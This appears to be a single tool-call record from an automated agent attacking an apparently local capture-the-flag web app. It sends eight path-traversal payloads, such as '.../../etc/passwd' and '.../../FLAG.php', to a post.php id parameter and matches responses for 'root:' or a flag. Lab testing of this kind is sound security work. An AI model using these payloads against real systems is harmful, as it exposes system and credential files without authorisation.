# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":700,"max-requests":8,"regexp-match":"Post not found|root:|FLAG\\{","url":"http://127.0.0.1:32875/post.php?id={{params(payload)}}","variables":{"payload":[".../../etc/passwd",".../../FLAG.php",".../../.../../etc/passwd",".../../.../../FLAG.php",".../../.../../.../../FLAG.php",".../../....//FLAG.php",".../../ScriptKiddie.php",".../../..../FLAG.php"]}},"identifier":"lfi_ellipslash_dotdot_escape"}
```

